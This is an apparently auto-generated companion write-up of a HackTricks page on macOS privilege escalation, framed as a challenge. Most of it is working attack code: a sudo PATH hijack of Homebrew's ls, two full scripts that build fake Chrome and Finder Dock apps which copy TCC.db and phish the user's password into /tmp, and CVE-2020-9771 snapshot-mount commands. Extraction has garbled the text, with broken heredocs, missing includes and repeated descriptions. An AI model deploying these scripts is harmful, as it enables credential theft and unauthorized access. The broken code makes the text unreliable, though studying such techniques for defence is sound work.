# macOS Privilege Escalation

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-134861350E97C76D`
> Repository: shishirsub10/hacktricks
> Original path: macos-hardening/macos-security-and-privilege-escalation/macos-privilege-escalation.md
> Source: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-privilege-escalation.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Unknown
**Difficulty:** 

## Description

If you came here looking for TCC privilege escalation go to: {% content-ref url="macos-security-protections/macos-tcc/" %} macos-tcc {% endcontent-ref %}

## Concept

If you came here looking for TCC privilege escalation go to: {% content-ref url="macos-security-protections/macos-tcc/" %} macos-tcc {% endcontent-ref %}

## Objective

Reproduce the documented solution for macOS Privilege Escalation and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Sudo Hijacking
- Dock Impersonation
- Dock Impersonation (command 2)
- CVE-2020-9771 - mount\_apfs TCC bypass and privilege escalation

## Tools

file

## Phases

### privilege_escalation: Sudo Hijacking

You can find the original Sudo Hijacking technique inside the Linux Privilege Escalation post. However, macOS maintains the user's PATH when he executes sudo. Which means that another way to achieve this attack would be to hijack other binaries that the victim sill execute when running sudo: Note that a user that uses the terminal will highly probable have Homebrew installed. So it's possible to hijack binaries in /opt/homebrew/bin.

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls  /tmp/privesc
fi
/bin/ls "\$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

### analysis: Dock Impersonation

Using some social engineering you could impersonate for example Google Chrome inside the dock and actually execute your own script: {% tabs %} {% tab title="Chrome Impersonation" %} Some suggestions: Check in the Dock if there is a Chrome, and in that case remove that entry and add the fake Chrome entry in the same position in the Dock array.&#x20; {% tab title="Finder Impersonation" %} Some suggestions: You cannot remove Finder from the Dock, so if you are going to add it to the Dock, you could

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c 
#include 
#include 

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=<REDACTED_SECRET> -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo \$PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat  /tmp/Google\ Chrome.app/Contents/Info.plist

    CFBundleExecutable
    Google Chrome
    CFBundleIdentifier
    com.google.Chrome
    CFBundleName
    Google Chrome
    CFBundleVersion
    1.0
    CFBundleShortVersionString
    1.0
    CFBundleInfoDictionaryVersion
    6.0
    CFBundlePackageType
    APPL
    CFBundleIconFile
    app

EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add 'tile-datafile-data_CFURLString/tmp/Google Chrome.app_CFURLStringType0'
sleep 0.1
killall Dock
```

### analysis: Dock Impersonation (command 2)

Using some social engineering you could impersonate for example Google Chrome inside the dock and actually execute your own script: {% tabs %} {% tab title="Chrome Impersonation" %} Some suggestions: Check in the Dock if there is a Chrome, and in that case remove that entry and add the fake Chrome entry in the same position in the Dock array.&#x20; {% tab title="Finder Impersonation" %} Some suggestions: You cannot remove Finder from the Dock, so if you are going to add it to the Dock, you could

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c 
#include 
#include 

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=<REDACTED_SECRET> -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo \$PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat  /tmp/Finder.app/Contents/Info.plist

    CFBundleExecutable
    Finder
    CFBundleIdentifier
    com.apple.finder
    CFBundleName
    Finder
    CFBundleVersion
    1.0
    CFBundleShortVersionString
    1.0
    CFBundleInfoDictionaryVersion
    6.0
    CFBundlePackageType
    APPL
    CFBundleIconFile
    app

EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add 'tile-datafile-data_CFURLString/tmp/Finder.app_CFURLStringType0'
sleep 0.1
killall Dock
```

### privilege_escalation: CVE-2020-9771 - mount\_apfs TCC bypass and privilege escalation

Any user (even unprivileged ones) can create and mount a time machine snapshot an access ALL the files of that snapshot.\ The only privileged needed is for the application used (like Terminal) to have Full Disk Access (FDA) access (kTCCServiceSystemPolicyAllfiles) which need to be granted by an admin. {% code overflow="wrap" %} A more detailed explanation can be found in the original report.

```bash
# Create snapshot
tmutil localsnapshot

# List snapshots
tmutil listlocalsnapshots /
Snapshots for disk /:
com.apple.TimeMachine.2023-05-29-001751.local

# Generate folder to mount it
cd /tmp # I didn it from this folder
mkdir /tmp/snap

# Mount it, "noowners" will mount the folder so the current user can access everything
/sbin/mount_apfs -o noowners -s com.apple.TimeMachine.2023-05-29-001751.local /System/Volumes/Data /tmp/snap

# Access it
ls /tmp/snap/Users/admin_user # This will work
```

## Source

- Repository: `shishirsub10/hacktricks`
- Path: `macos-hardening/macos-security-and-privilege-escalation/macos-privilege-escalation.md`
- Commit: `fcad8c5032a6cd8acbc7efe7ec98c91c36953915`
- URL: https://github.com/shishirsub10/hacktricks/blob/fcad8c5032a6cd8acbc7efe7ec98c91c36953915/macos-hardening/macos-security-and-privilege-escalation/macos-privilege-escalation.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
